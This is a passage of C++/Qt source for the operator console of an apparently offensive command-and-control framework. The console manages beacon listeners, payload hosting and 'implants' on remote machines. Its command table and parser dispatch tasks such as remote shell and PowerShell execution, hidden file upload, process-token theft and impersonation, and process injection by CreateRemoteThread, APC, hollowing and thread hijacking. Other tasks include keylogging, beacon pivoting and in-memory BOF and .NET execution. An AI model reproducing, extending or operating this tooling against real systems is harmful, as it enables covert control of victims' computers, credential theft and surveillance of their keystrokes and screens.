    const QDateTime now = QDateTime::currentDateTimeUtc();
    for (int r = 0; r < m_agentsTable->rowCount(); ++r) {
        QTableWidgetItem *item = m_agentsTable->item(r, 10);
        if (!item) {
            continue;
        }
        const QDateTime seen = item->data(Qt::UserRole).toDateTime();
        const QString text = seen.isValid() ? formatSeenAge(seen, now)
                                            : QStringLiteral("(pending)");
        if (item->text() != text) {
            item->setText(text);
        }
    }
}

void MainWindow::showStatusMessage(const QString &message, int timeoutMs)
{
    m_statusMessageText = message;
    updateStatusMessageLayout();
    if (timeoutMs > 0) {
        m_statusClearTimer.start(timeoutMs);
    } else {
        m_statusClearTimer.stop();
    }
}

// Binds the transient status label for the shared policy guards
// (uicommon.h): requireConnection/requireSelection take the message +
// timeout as a callable, so the standard wording and tier live with the
// policy instead of at each call site.
ShowStatusMessage MainWindow::statusMessageSink()
{
    return [this](const QString &message, int timeoutMs) {
        showStatusMessage(message, timeoutMs);
    };
}

// The save confirmation (plan §3.1): the console line is the persistent
// record of where the file landed; the transient status is the standard
// "saved <path>" at the linger tier (kStatusErrorMs — the two save sites
// split between 5000 and 6000 before this unification). *consoleLine*
// names the saved artifact for the console ("saved <path>" for the
// Downloads-tab save, "payload saved to <path>" for the payload download).
void MainWindow::notifySavedFile(const QString &path, const QString &consoleLine)
{
    appendConsole(consoleLine);
    showStatusMessage(QStringLiteral("saved %1").arg(path), kStatusErrorMs);
}

// The hosting URL copy: the console keeps the full URL (its only
// persistent record), the transient status is the standard
// "hosting URL copied" notice.
void MainWindow::notifyHostingUrlCopied(const QString &url)
{
    appendConsole(QStringLiteral("hosting URL copied: %1").arg(url));
    showStatusMessage(QStringLiteral("hosting URL copied"), kStatusNoticeMs);
}

// The hosting bind failure: the console line names the endpoint and port
// the socket failed on; the transient status carries the server's error
// text at the linger tier (kStatusErrorMs).
void MainWindow::notifyHostingBindError(const QString &endpoint, int port,
                                        const QString &bindError)
{
    appendConsole(QStringLiteral("payload hosting bind error on %1:%2: %3")
                      .arg(endpoint)
                      .arg(port)
                      .arg(bindError));
    showStatusMessage(QStringLiteral("hosting bind error: %1").arg(bindError),
                      kStatusErrorMs);
}

void MainWindow::updateStatusMessageLayout()
{
    if (!m_statusMessage) {
        return;
    }
    // Left-anchored replacement for QStatusBar::showMessage: a plain
    // status-bar widget (see buildUi), so the fixed labels next to it are
    // never hidden behind it. The stretch factor keeps them pinned left
    // while this truncates.
    // QLabel's minimum width follows its text, so a long path in a
    // narrow window would bloat the whole status line: display an
    // elided middle-truncated form (keeps both ends legible) and put
    // the full text in the tooltip.
    const QString &message = m_statusMessageText;
    const QFontMetrics fm(m_statusMessage->font());
    const QLayout *layout = statusBar()->layout();
    int reservedWidth = layout->contentsMargins().left()
        + layout->contentsMargins().right();
    int fixedLabelCount = 0;
    const auto reserveLabel = [&reservedWidth, &fixedLabelCount](const QLabel *label) {
        // isHidden(), rather than isVisible(), also works before the main
        // window has been shown for the first time.
        if (label && !label->isHidden()) {
            reservedWidth += label->sizeHint().width();
            ++fixedLabelCount;
        }
    };
    reserveLabel(m_countsLabel);
    reserveLabel(m_connLabel);
    reserveLabel(m_hostingServerLabel);
    // Reserve the gaps between the fixed labels and the final gap before
    // the message label.
    reservedWidth += fixedLabelCount * layout->spacing();
    const int maxWidth = qMax(
        0, statusBar()->contentsRect().width() - reservedWidth);
    const QString display = fm.horizontalAdvance(message) > maxWidth
        ? fm.elidedText(message, Qt::ElideMiddle, maxWidth)
        : message;
    if (m_statusMessage->text() != display) {
        m_statusMessage->setText(display);
    }
    m_statusMessage->setToolTip(message.isEmpty() ? QString() : message);
}

void MainWindow::resizeEvent(QResizeEvent *event)
{
    QMainWindow::resizeEvent(event);
    updateStatusMessageLayout();
}

void MainWindow::updateStatusCounts()
{
    if (!m_countsLabel) {
        return;
    }
    const QString counts =
        QStringLiteral("Listeners: %1 | Agents: %2 | BOFs: %3 | .NET: %4 | Payloads: %5")
            .arg(m_listeners.size())
            .arg(m_agents.size())
            .arg(m_bofs.size())
            .arg(m_dotnets.size())
            .arg(m_payloads.size());
    // In-place update avoids the show/hide flashes caused by transient
    // status messages, and the guard skips repaints when nothing changed.
    if (m_countsLabel->text() != counts) {
        m_countsLabel->setText(counts);
        updateStatusMessageLayout();
    }
}

void MainWindow::onAgentsReceived(const QJsonArray &agents)
{
    m_agents = agents; // cached so a later listener refresh can re-resolve
    updateStatusCounts();
    populateAgentsTable(agents);
    m_graphView->setAgents(agents);
}

void MainWindow::onAgentRowChanged(int row, int)
{
    if (row < 0) {
        return;
    }
    QTableWidgetItem *item = m_agentsTable->item(row, 0);
    if (!item) {
        return;
    }
    const QString id = item->data(Qt::UserRole).toString();
    if (id == m_selectedAgentId) {
        return; // selection re-applied by a refresh; detail already loaded
    }
    m_selectedAgentId = id;
    // The graph mirrors the table's selection (loop-free: the graph's
    // setSelectedAgent emits nothing back).
    m_graphView->setSelectedAgent(id);
    populateTasksTable({});
    // The bottom-pane viewers are per-agent: each swaps in the selected
    // implant's cached state (file tree, ps snapshot, screenshot gallery,
    // downloads list) instead of starting blank.
    m_filesBrowser->openAgent(id, QString(), /*autoOpen=*/false);
    m_processTree->setAgent(id, QString());
    // The screenshots gallery swaps in its cache; the refetch keeps it
    // fresh (captures that landed while the implant was off-screen).
    m_screenshotsViewer->setAgent(id, QString());
    m_api.listScreenshots(id);
    // Same for the downloads list (downloads that landed while the
    // implant was off-screen arrive with the refetch).
    m_downloadsViewer->setAgent(id, QString());
    m_api.listDownloads(id);
    // Cobalt Strike style: the command bar appears for the selected implant,
    // the console switches to that implant's own log, and the prompt picks
    // up that implant's working directory.
    m_selectedAgentName.clear();
    m_commandCwd = m_agentCwd.value(id);
    updateCommandPrompt();
    m_commandBar->setVisible(true);
    renderConsole();
    m_commandEdit->setFocus();
    m_api.getAgent(id);
    // One-time session rehydration per run: the server keeps a persistent
    // session record for every implant (console transcript, ps snapshot,
    // directory listings, cwd — docs/protocol.md "Session state"); fetch
    // it the first time this implant is selected so a client restart (or
    // a switch away and back) restores the working view.
    if (!m_rehydrated.contains(id)) {
        m_rehydrated.insert(id);
        m_api.fetchAgentSession(id);
    }
}

QString MainWindow::selectedAgentId() const
{
    return m_selectedAgentId;
}

QString MainWindow::selectedTaskId() const
{
    if (m_tasksTable->currentRow() < 0) {
        return {};
    }
    QTableWidgetItem *item = m_tasksTable->item(m_tasksTable->currentRow(), 0);
    return item ? item->data(Qt::UserRole).toString() : QString();
}

void MainWindow::onAgentDetail(const QJsonObject &agent, const QJsonArray &recentTasks)
{
    if (agent.value(QStringLiteral("id")).toString() != m_selectedAgentId) {
        return; // stale response for a previous selection
    }
    // The identity fields (name/status/host/user/ip/sleep/pending) live in
    // the Agents tab rows; the detail fetch only feeds the command prompt
    // and the Jobs table here.
    m_selectedAgentName = agent.value(QStringLiteral("name")).toString();
    m_selectedAgentJson = agent; // sleep/jitter prefill for the quick actions
    m_filesBrowser->setAgentName(m_selectedAgentName);
    // Same-id setAgent calls only refresh the label — the cached tree,
    // ps snapshot, gallery and downloads list stay as they are.
    m_processTree->setAgent(m_selectedAgentId, m_selectedAgentName);
    m_screenshotsViewer->setAgent(m_selectedAgentId, m_selectedAgentName);
    m_downloadsViewer->setAgent(m_selectedAgentId, m_selectedAgentName);
    updateCommandPrompt();
    populateTasksTable(recentTasks);
}

void MainWindow::deleteAgent()
{
    const QString id = selectedAgentId();
    if (!requireSelection(statusMessageSink(), !id.isEmpty(),
                          QStringLiteral("an agent"))) {
        return;
    }
    if (confirmDestructive(this, QStringLiteral("Delete agent"),
                           QStringLiteral("Delete agent %1 with its tasks and "
                                          "results?")
                               .arg(id))) {
        m_api.deleteAgent(id);
    }
}

// ---------------------------------------------------------------- listeners

void MainWindow::refreshListeners()
{
    if (!m_api.isConfigured()) {
        return;
    }
    m_api.listListeners();
}

void MainWindow::scheduleListenerRefresh()
{
    m_listenerRefreshTimer.start();
}

void MainWindow::onListenersReceived(const QJsonArray &listeners)
{
    m_listeners = listeners;
    updateStatusCounts();
    populateListenersTable(listeners);
    // The graph's egress edges resolve listener names/ids from this feed;
    // re-sync so edges appear even when the listener list lands after the
    // agent list (both are fetched concurrently on connect).
    m_graphView->setListeners(listeners);
    // The agents table's Listener column resolves names from this cache;
    // re-populate so names show up even when the listener list lands
    // after the agent list (both are fetched concurrently on connect).
    if (!m_agents.isEmpty()) {
        populateAgentsTable(m_agents);
    }
}

void MainWindow::populateListenersTable(const QJsonArray &listeners)
{
    m_listenersTable->setRowCount(static_cast<int>(listeners.size()));
    int row = 0;
    for (const QJsonValue &value : listeners) {
        const QJsonObject listener = value.toObject();
        const QString id = listener.value(QStringLiteral("id")).toString();
        const bool enabled = listener.value(QStringLiteral("enabled")).toBool();

        auto *nameItem = new QTableWidgetItem(listener.value(QStringLiteral("name")).toString());
        nameItem->setData(Qt::UserRole, id);
        // The full record rides along so Edit/Toggle/Generate need no extra fetch.
        nameItem->setData(Qt::UserRole + 1, QVariant::fromValue(listener));
        m_listenersTable->setItem(row, 0, nameItem);
        m_listenersTable->setItem(
            row, 1, new QTableWidgetItem(listener.value(QStringLiteral("host")).toString()));
        m_listenersTable->setItem(
            row, 2, new QTableWidgetItem(QString::number(listener.value(QStringLiteral("port")).toInt())));
        const QString kind = listener.value(QStringLiteral("kind")).toString(QStringLiteral("http"));
        auto *kindItem = new QTableWidgetItem(kind);
        if (kind == QStringLiteral("dns")) {
            kindItem->setToolTip(QStringLiteral("DNS beacon: chunked TXT queries "
                                                "over UDP on the port above"));
        } else if (kind == QStringLiteral("tcp")) {
            kindItem->setToolTip(QStringLiteral("Raw TCP: bare Halite frames on the "
                                                "port above, no HTTP framing"));
        }
        m_listenersTable->setItem(row, 3, kindItem);
        m_listenersTable->setItem(
            row, 4, new QTableWidgetItem(listener.value(QStringLiteral("domain")).toString()));
        m_listenersTable->setItem(
            row, 5, new QTableWidgetItem(QString::number(listener.value(QStringLiteral("sleep")).toInt())));
        m_listenersTable->setItem(
            row, 6, new QTableWidgetItem(QString::number(listener.value(QStringLiteral("jitter")).toInt())));
        m_listenersTable->setItem(row, 7, new QTableWidgetItem(enabled ? QStringLiteral("yes")
                                                                       : QStringLiteral("no")));

        auto *socketItem = new QTableWidgetItem;
        if (!enabled) {
            socketItem->setText(QStringLiteral("off"));
        } else if (listener.value(QStringLiteral("listening")).toBool()) {
            socketItem->setText(QStringLiteral("up"));
        } else {
            const QString bindError = listener.value(QStringLiteral("bind_error")).toString();
            socketItem->setText(bindError.isEmpty() ? QStringLiteral("down")
                                                    : QStringLiteral("bind error"));
            if (!bindError.isEmpty()) {
                socketItem->setToolTip(bindError);
            }
        }
        m_listenersTable->setItem(row, 8, socketItem);
        m_listenersTable->setItem(
            row, 9, new QTableWidgetItem(QString::number(listener.value(QStringLiteral("agent_count")).toInt())));
        m_listenersTable->setItem(
            row, 10, new QTableWidgetItem(QString::number(listener.value(QStringLiteral("payload_count")).toInt())));
        m_listenersTable->setItem(
            row, 11, new QTableWidgetItem(listener.value(QStringLiteral("created_at")).toString()));
        row++;
    }

    // Restore the selection across refreshes.
    if (!m_selectedListenerId.isEmpty()) {
        for (int r = 0; r < m_listenersTable->rowCount(); r++) {
            if (m_listenersTable->item(r, 0) &&
                m_listenersTable->item(r, 0)->data(Qt::UserRole).toString() ==
                    m_selectedListenerId) {
                m_listenersTable->setCurrentCell(r, 0);
                break;
            }
        }
    }
}

void MainWindow::onListenerRowChanged(int row, int)
{
    if (row < 0) {
        return;
    }
    QTableWidgetItem *item = m_listenersTable->item(row, 0);
    if (!item) {
        return;
    }
    const QString id = item->data(Qt::UserRole).toString();
    if (id == m_selectedListenerId) {
        return; // selection re-applied by a refresh; state already current
    }
    m_selectedListenerId = id;
    const QJsonObject listener = item->data(Qt::UserRole + 1).toJsonObject();
    m_toggleListenerButton->setText(listener.value(QStringLiteral("enabled")).toBool()
                                        ? QStringLiteral("Disable")
                                        : QStringLiteral("Enable"));
}

QString MainWindow::selectedListenerId() const
{
    if (!m_listenersTable || m_listenersTable->currentRow() < 0) {
        return {};
    }
    QTableWidgetItem *item = m_listenersTable->item(m_listenersTable->currentRow(), 0);
    return item ? item->data(Qt::UserRole).toString() : QString();
}

QJsonObject MainWindow::selectedListener() const
{
    if (!m_listenersTable || m_listenersTable->currentRow() < 0) {
        return {};
    }
    QTableWidgetItem *item = m_listenersTable->item(m_listenersTable->currentRow(), 0);
    if (!item) {
        return {};
    }
    return item->data(Qt::UserRole + 1).toJsonObject();
}

void MainWindow::addListener()
{
    if (!requireConnection(statusMessageSink(), m_api.isConfigured())) {
        return;
    }
    ListenerDialog dialog(this);
    if (dialog.exec() == QDialog::Accepted) {
        m_api.createListener(dialog.fields());
    }
}

void MainWindow::editListener()
{
    const QJsonObject listener = selectedListener();
    if (!requireSelection(statusMessageSink(), !listener.isEmpty(),
                          QStringLiteral("a listener"))) {
        return;
    }
    ListenerDialog dialog(this);
    dialog.setListener(listener);
    if (dialog.exec() == QDialog::Accepted) {
        m_api.patchListener(listener.value(QStringLiteral("id")).toString(), dialog.fields());
    }
}

void MainWindow::toggleListener()
{
    const QJsonObject listener = selectedListener();
    const QString id = listener.value(QStringLiteral("id")).toString();
    if (!requireSelection(statusMessageSink(), !id.isEmpty(),
                          QStringLiteral("a listener"))) {
        return;
    }
    // Kill switch: the server closes the socket and rejects check-ins while
    // the row stays, so agents fall back to the main-port bypass.
    QJsonObject fields;
    fields.insert(QStringLiteral("enabled"), !listener.value(QStringLiteral("enabled")).toBool());
    m_api.patchListener(id, fields);
}

void MainWindow::deleteListener()
{
    const QString id = selectedListenerId();
    if (!requireSelection(statusMessageSink(), !id.isEmpty(),
                          QStringLiteral("a listener"))) {
        return;
    }
    if (confirmDestructive(
            this, QStringLiteral("Delete listener"),
            QStringLiteral("Delete listener %1? Its socket closes; attributed "
                           "agents and payloads keep working via the main port.")
                .arg(id))) {
        m_api.deleteListener(id);
    }
}

// -------------------------------------------------------------------- tasks
//
// Commands are typed into the command bar (Cobalt Strike beacon style) and
// map onto the implant's task types. Local commands (help/clear/history)
// never reach the server.

namespace {

struct CommandSpec {
    const char *name;        // first word of the row; drives Tab completion
    const char *usage;       // syntax, help table's left column
    const char *description; // help table's right column; \n = hard line break
};

// One row per invocable form: sub-commands (timeloop list, token
// restore, ...) get their own row sharing the parent's name, so the
// help renderer can align every description in a single column right
// of the widest syntax line instead of hand-padding each one.
const CommandSpec commandSpecs[] = {
    {"help", "help", "show this help"},
    {"clear", "clear", "clear the console"},
    {"history", "history", "show command history"},
    {"timeloop", "timeloop <count> <interval_sec> <command...>",
     "repeat <command> <count> times, <interval_sec> seconds apart "
     "(0 = burst the whole queue). Any command works as the body; "
     "each iteration's result is prefixed [loop i/N]. The loop runs "
     "server-side, so it survives a console switch or client restart."},
    {"timeloop", "timeloop list", "show this implant's loops"},
    {"timeloop", "timeloop stop <id>",
     "stop further iterations (queued ones still run)"},
    {"sysinfo", "sysinfo | info", "operating system info"},
    {"shell", "shell <command>", "run a cmd.exe command"},
    {"powershell", "powershell <script>", "run a PowerShell command"},
    {"exec", "exec <path> [args...]", "execute a program"},
    {"ls", "ls [path] | dir [path]", "list a directory (default: cwd)"},
    {"cat", "cat <path> | type <path>", "show a file"},
    {"download", "download <path>", "download a file (base64 result)"},
    {"upload", "upload [--hidden] <local> <remote>",
     "upload a local file (base64)"},
    {"del", "del <path>", "delete a file or empty dir"},
    {"cd", "cd <path>", "change the implant's directory"},
    {"ps", "ps", "process list"},
    {"privs", "privs", "current privileges"},
    {"screenshot", "screenshot", "virtual-desktop screenshot"},
    {"spawn", "spawn <path> [args...]", "spawn a process"},
    {"spawnas", "spawnas <pid> <path> [args...]",
     "spawn with a token (from pid)"},
    {"token", "token steal [pid] [label]",
     "steal a process token into the implant's vault (no pid = the "
     "implant's own; a numeric first arg is a pid, anything else a "
     "label)"},
    {"token", "token impersonate <slot>", "impersonate a vaulted token"},
    {"token", "token restore",
     "revert to the implant's own token (rev2self)"},
    {"token", "token list", "list the vault's slots"},
    {"sleep", "sleep <seconds> [jitter%]", "change beacon sleep/jitter"},
    {"kill", "kill", "exit the implant"},
    {"killproc", "killproc <pid>", "force-terminate a process by PID"},
    {"inject", "inject <method> <pid> <src>",
     "inject a 'bin' blob; src: payload id or local file. methods:\n"
     "  createremotethread - CreateRemoteThread\n"
     "  apc - QueueUserAPC on a target thread\n"
     "  processhollowing - suspended clone of PID's image, hollowed + "
     "resumed\n"
     "  threadhijack - suspend a thread, run the blob there, restore "
     "its context"},
    {"keylog", "keylog start|stop|flush [interval]",
     "keystroke capture. start: begin capture (optional interval: "
     "auto-flush every N seconds); flush: keys seen since the last "
     "report; stop: full buffer, capture ends"},
    {"pivot", "pivot <port> [bind]",
     "beacon->beacon pivot: listen on <port> (optional bind address, "
     "default 127.0.0.1); point a tcp-transport implant at it to "
     "relay its check-ins"},
    {"bof", "bof <name-or-id> [args...]",
     "run a stored BOF (COFF object file) in the implant; manage "
     "objects in the BOFs tab; Tab completes stored names"},
    {"dotnet", "dotnet inline|subproc <name[@version]-or-id> [args...]",
     "run a stored .NET executable on the implant. inline hosts .NET "
     "Framework 4.x assemblies in the implant process (mscoree); "
     "subproc spawns the executable as a normal process. Manage files "
     "in the Dotnet tab; Tab completes modes/names"},
};

// Word-wrap one line of text to at most `width` columns, appending the
// wrapped lines to `out`. Words longer than `width` are hard-split so
// no output line overflows. A manual leading indent is preserved and
// carried onto every wrapped line. Backs the help table's description
// column.
static void wrapText(const QString &text, int width, QStringList &out)
{
    int indentLen = 0;
    while (indentLen < text.size() && text.at(indentLen) == QLatin1Char(' ')) {
        indentLen++;
    }
    const QString indent(indentLen, QLatin1Char(' '));
    QString line;
    const auto words =
        text.mid(indentLen).split(QLatin1Char(' '), Qt::SkipEmptyParts);
    for (const QString &word : words) {
        if (line.isEmpty()) {
            line = word;
        } else if (line.size() + 1 + word.size() <= width) {
            line += QLatin1Char(' ') + word;
        } else {
            out.append(indent + line);
            line = word;
        }
        while (line.size() > width) {
            out.append(indent + line.left(width));
            line = line.mid(width);
        }
    }
    out.append(indent + line);
}

// Longest common prefix (compared case-insensitively) of a non-empty
// candidate list - backs the command bar's Tab completion.
static QString longestCommonPrefix(const QStringList &matches)
{
    QString common = matches.first();
    for (const QString &match : matches) {
        int len = 0;
        const int maxLen = qMin(common.size(), match.size());
        while (len < maxLen &&
               common.at(len).toLower() == match.at(len).toLower()) {
            len++;
        }
        common.truncate(len);
    }
    return common;
}

} // namespace

void MainWindow::updateCommandPrompt()
{
    const QString name =
        m_selectedAgentName.isEmpty() ? m_selectedAgentId : m_selectedAgentName;
    QString prompt = QStringLiteral("BEACON %1").arg(name);
    if (!m_commandCwd.isEmpty()) {
        prompt += QStringLiteral(" %1").arg(m_commandCwd);
    }
    // Pivot attribution (docs/protocol.md "Pivoting"): a relayed implant
    // shows who its parent is in the prompt too. Resolved against the
    // cached agent rows; a stale cache falls back to the raw parent id.
    const QJsonValue parentId =
        m_selectedAgentJson.value(QStringLiteral("parent_agent_id"));
    if (!parentId.isNull() && !parentId.isUndefined()) {
        const QString parentIdStr = parentId.toString();
        QString label = parentIdStr;
        for (const QJsonValue &value : m_agents) {
            const QJsonObject agent = value.toObject();
            if (agent.value(QStringLiteral("id")).toString() != parentIdStr) {
                continue;
            }
            const QString hostname =
                agent.value(QStringLiteral("hostname")).toString();
            label = hostname.isEmpty()
                        ? agent.value(QStringLiteral("name")).toString()
                        : hostname;
            break;
        }
        prompt += QStringLiteral(" [via %1]").arg(label);
    }
    m_commandPrompt->setText(prompt + QStringLiteral(" >"));
}

// Whitespace splitter with single/double quote support, for commands that
// take a program path plus an argument list (exec/spawn/spawnas/upload).
QStringList MainWindow::tokenizeArgs(const QString &text)
{
    QStringList tokens;
    QString current;
    bool inToken = false;
    QChar quote;
    for (const QChar ch : text) {
        if (!quote.isNull()) {
            if (ch == quote) {
                quote = QChar();
            } else {
                current.append(ch);
            }
        } else if (ch == '\'' || ch == '"') {
            quote = ch;
            inToken = true;
        } else if (ch == QLatin1Char(' ') || ch == QLatin1Char('\t')) {
            if (inToken) {
                tokens.append(current);
                current.clear();
                inToken = false;
            }
        } else {
            current.append(ch);
            inToken = true;
        }
    }
    if (inToken) {
        tokens.append(current);
    }
    return tokens;
}

void MainWindow::runCommand()
{
    const QString line = m_commandEdit->text().trimmed();
    m_commandEdit->clear();
    if (line.isEmpty()) {
        return;
    }

    // History: newest first; m_historyPos tracks what the line editor shows.
    m_commandHistory.prepend(line);
    while (m_commandHistory.size() > 200) {
        m_commandHistory.removeLast();
    }
    m_historyPos = -1;

    runCommandLine(line);
}

// Parses and dispatches one command line. The typed bar and the
// agents-table quick actions share this path, so history, the per-implant
// log echo, dispatch matching and result rendering behave identically.
void MainWindow::runCommandLine(const QString &line)
{
    // Everything typed into the bar belongs to the selected implant's log.
    const QString agentId = selectedAgentId();
    auto say = [this, agentId](const QString &text) {
        if (agentId.isEmpty()) {
            appendConsole(text);
        } else {
            appendAgentLog(agentId, text);
        }
    };

    say(QStringLiteral("> %1").arg(line));

    const int space = line.indexOf(QLatin1Char(' '));
    const QString cmd =
        (space < 0 ? line : line.left(space)).toLower();
    const QString rest = space < 0 ? QString() : line.mid(space + 1).trimmed();

    // ---- local commands
    if (cmd == QLatin1String("help")) {
        // Two-column table: syntax on the left, description on the
        // right. Every description shares one column — two spaces
        // right of the widest syntax line — and word-wraps at
        // kDescWidth; continuation lines align under the first
        // description character.
        int usageWidth = 0;
        for (const auto &row : commandSpecs) {
            usageWidth = qMax(usageWidth,
                              int(QString::fromLatin1(row.usage).size()));
        }
        const int gutter = usageWidth + 2;
        constexpr int kDescWidth = 58;
        QString help = QStringLiteral("commands (type into the bar, results land in "
                                      "the console):\n");
        // Continuation lines line up under the first description
        // character: the row's own two-space indent plus the gutter.
        const QString indent(gutter + 2, QLatin1Char(' '));
        for (const auto &row : commandSpecs) {
            const QString usage = QString::fromLatin1(row.usage);
            const QString desc = QString::fromLatin1(row.description);
            if (desc.isEmpty()) {
                help += QStringLiteral("  %1\n").arg(usage);
                continue;
            }
            QStringList descLines;
            for (const QString &hard : desc.split(QLatin1Char('\n'))) {
                wrapText(hard, kDescWidth, descLines);
            }
            help += QStringLiteral("  %1%2\n")
                        .arg(usage.leftJustified(gutter), descLines.first());
            descLines.removeFirst(); // the indented remainder below
            for (const QString &line : descLines) {
                help += indent + line + QLatin1Char('\n');
            }
        }
        say(help.trimmed());
        return;
    }
    if (cmd == QLatin1String("clear")) {
        // Clears the log currently on screen, not just the widget.
        if (agentId.isEmpty()) {
            m_generalLog.clear();
        } else {
            m_agentLogs[agentId].clear();
        }
        renderConsole();
        return;
    }
    if (cmd == QLatin1String("history")) {
        QString hist;
        for (int i = 0; i < m_commandHistory.size(); ++i) {
            hist += QStringLiteral("  %1  %2\n")
                        .arg(i + 1, 3)
                        .arg(m_commandHistory.at(i));
        }
        say(hist.trimmed().isEmpty() ? QStringLiteral("  (no history)")
                                     : hist.trimmed());
        return;
    }

    if (agentId.isEmpty()) {
        say(QStringLiteral("select an agent first"));
        return;
    }

    // ---- timeloop wrapper (docs/protocol.md "TimeLoop"): repeats an
    // inner command. Not a task type itself, so it is peeled off here;
    // its inner command goes through the shared parser below.
    if (cmd == QLatin1String("timeloop")) {
        runTimeloop(rest, agentId);
        return;
    }

    // ---- map the command onto an implant task
    QString type;
    QJsonObject args;
    parseCommand(line, agentId, type, args);
    if (type.isEmpty()) {
        return; // usage error already said into the log
    }

    // Remember the dispatch so the server's task events for it (created /
    // dispatched / complete) are recognised and render beacon-style. Matched
    // by (agent, type, args) — robust against the WebSocket broadcast and
    // the REST reply arriving in either order.
    ConsoleDispatch dispatch;
    dispatch.agentId = agentId;
    dispatch.type = type;
    dispatch.args = args;
    m_consoleDispatches.append(dispatch);
    while (m_consoleDispatches.size() > 64) {
        m_consoleDispatches.removeFirst();
    }
    m_api.createTask(agentId, type, args);
}

// Maps one command line onto a task (type + args) — shared by
// runCommandLine and the `timeloop` wrapper. *type* stays empty on a
// usage error (the message is said into *agentId*'s log). The bodies are
// the old inline chain from runCommandLine, unchanged apart from the
// bare-bof recursion.
void MainWindow::parseCommand(const QString &line, const QString &agentId,
                              QString &type, QJsonObject &args)
{
    auto say = [this, agentId](const QString &text) {
        if (agentId.isEmpty()) {
            appendConsole(text);
        } else {
            appendAgentLog(agentId, text);
        }
    };

    const int space = line.indexOf(QLatin1Char(' '));
    const QString cmd =
        (space < 0 ? line : line.left(space)).toLower();
    const QString rest = space < 0 ? QString() : line.mid(space + 1).trimmed();

    if (cmd == QLatin1String("sysinfo") || cmd == QLatin1String("info")) {
        type = QStringLiteral("sysinfo");
    } else if (cmd == QLatin1String("shell") || cmd == QLatin1String("powershell")) {
        if (rest.isEmpty()) {
            say(QStringLiteral("usage: %1 <command>").arg(cmd));
            return;
        }
        type = cmd;
        args.insert(QStringLiteral("command"), rest);
    } else if (cmd == QLatin1String("exec") || cmd == QLatin1String("spawn")) {
        const QStringList tokens = tokenizeArgs(rest);
        if (tokens.isEmpty()) {
            say(QStringLiteral("usage: %1 <path> [args...]").arg(cmd));
            return;
        }
        type = cmd;
        args.insert(QStringLiteral("path"), tokens.first());
        QJsonArray argList;
        for (int i = 1; i < tokens.size(); ++i) {
            argList.append(tokens.at(i));
        }
        args.insert(QStringLiteral("args"), argList);
    } else if (cmd == QLatin1String("spawnas")) {
        const QStringList tokens = tokenizeArgs(rest);
        bool ok = false;
        const qint64 pid = tokens.isEmpty() ? 0 : tokens.first().toLongLong(&ok);
        if (tokens.size() < 2 || !ok) {
            say(QStringLiteral("usage: spawnas <pid> <path> [args...]"));
            return;
        }
        type = QStringLiteral("spawnas");
        args.insert(QStringLiteral("pid"), pid);
        args.insert(QStringLiteral("path"), tokens.at(1));
        QJsonArray argList;
        for (int i = 2; i < tokens.size(); ++i) {
            argList.append(tokens.at(i));
        }
        args.insert(QStringLiteral("args"), argList);
    } else if (cmd == QLatin1String("token")) {
        // Token vault (docs/protocol.md "Token vault"): the subcommand is
        // the task's action; steal's optional pid/label and impersonate's
        // 1-based slot map onto the server-validated args (routes.cr
        // validate_token_args).
        const QStringList tokens = tokenizeArgs(rest);
        if (tokens.isEmpty()) {
            say(QStringLiteral("usage: token steal [pid] [label] | token "
                              "impersonate <slot> | token restore | token list"));
            return;
        }
        const QString sub = tokens.first().toLower();
        if (sub != QLatin1String("steal") && sub != QLatin1String("impersonate") &&
            sub != QLatin1String("restore") && sub != QLatin1String("list")) {
            say(QStringLiteral("usage: token steal [pid] [label] | token "
                              "impersonate <slot> | token restore | token list"));
            return;
        }
        type = QStringLiteral("token");
        args.insert(QStringLiteral("action"), sub);
        if (sub == QLatin1String("steal")) {
            // A numeric first arg is a pid; anything else is the label.
            bool ok = false;
            const qint64 pid = tokens.value(1).toLongLong(&ok);
            if (ok && pid > 0) {
                args.insert(QStringLiteral("pid"), pid);
                if (tokens.size() > 2) {
                    args.insert(QStringLiteral("label"),
                                tokens.mid(2).join(QLatin1Char(' ')));
                }
            } else if (tokens.size() > 1) {
                args.insert(QStringLiteral("label"),
                            tokens.mid(1).join(QLatin1Char(' ')));
            }
        } else if (sub == QLatin1String("impersonate")) {
            bool ok = false;
            const qint64 slot = tokens.value(1).toLongLong(&ok);
            if (tokens.size() != 2 || !ok || slot < 1 || slot > 16) {
                say(QStringLiteral("usage: token impersonate <slot> (1-16) — "
                                  "token list shows the slots"));
                return;
            }
            args.insert(QStringLiteral("slot"), slot);
        }
    } else if (cmd == QLatin1String("ls") || cmd == QLatin1String("dir")) {
        type = QStringLiteral("dir");
        args.insert(QStringLiteral("path"), rest); // empty = implant's cwd
    } else if (cmd == QLatin1String("cat") || cmd == QLatin1String("type")) {
        if (rest.isEmpty()) {
            say(QStringLiteral("usage: %1 <path>").arg(cmd));
            return;
        }
        type = QStringLiteral("type");
        args.insert(QStringLiteral("path"), rest);
    } else if (cmd == QLatin1String("download")) {
        if (rest.isEmpty()) {
            say(QStringLiteral("usage: download <path>"));
            return;
        }
        type = QStringLiteral("download");
        args.insert(QStringLiteral("path"), rest);
    } else if (cmd == QLatin1String("upload")) {
        QStringList tokens = tokenizeArgs(rest);
        bool hidden = false;
        if (!tokens.isEmpty() && tokens.first() == QLatin1String("--hidden")) {
            hidden = true; // mark the written file hidden on the implant
            tokens.removeFirst();
        }
        if (tokens.size() < 2) {
            say(QStringLiteral("usage: upload [--hidden] <local-file> "
                               "<remote-path>"));
            return;
        }
        QFile local(tokens.first());
        if (!local.open(QIODevice::ReadOnly)) {
            say(QStringLiteral("could not read %1").arg(tokens.first()));
            return;
        }
        const QByteArray raw = local.readAll();
        local.close();
        type = QStringLiteral("upload");
        args.insert(QStringLiteral("path"), tokens.at(1));
        args.insert(QStringLiteral("data_b64"), QString::fromLatin1(raw.toBase64()));
        args.insert(QStringLiteral("overwrite"), true);
        if (hidden) {
            args.insert(QStringLiteral("hidden"), true);
        }
    } else if (cmd == QLatin1String("del")) {
        if (rest.isEmpty()) {
            say(QStringLiteral("usage: del <path>"));
            return;
        }
        // Dedicated task type: DeleteFileA (empty directories fall back
        // to RemoveDirectoryA); hidden/read-only attributes are cleared
        // first. The Files tab's right-click routes here too.
        type = QStringLiteral("del");
        args.insert(QStringLiteral("path"), rest);
    } else if (cmd == QLatin1String("cd")) {
        if (rest.isEmpty()) {
            say(QStringLiteral("usage: cd <path>"));
            return;
        }
        type = QStringLiteral("cd");
        args.insert(QStringLiteral("path"), rest);
    } else if (cmd == QLatin1String("ps") || cmd == QLatin1String("privs")) {
        type = cmd;
    } else if (cmd == QLatin1String("screenshot")) {
        type = QStringLiteral("screenshot");
